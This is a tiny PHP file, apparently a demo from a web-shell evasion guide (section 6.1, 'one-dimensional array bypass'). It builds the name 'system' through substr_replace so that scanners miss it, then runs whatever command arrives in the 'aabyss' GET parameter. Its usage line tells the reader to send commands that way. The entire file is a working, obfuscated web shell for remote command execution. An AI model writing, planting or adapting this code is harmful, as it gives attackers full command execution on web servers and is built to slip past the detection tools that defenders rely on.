<?php
// Demo for Guide 6.1 One-Dimensional Array | 手册 6.1 一维数组绕过
// substr_replace 拼接出 system，存入数组后执行
// 用法 Usage: GET aabyss=<command>
$f = substr_replace("systxx","em",4);         // system（高危函数）
$z = array($array = array('a'=>$f($_GET['aabyss'])));
var_dump($z);
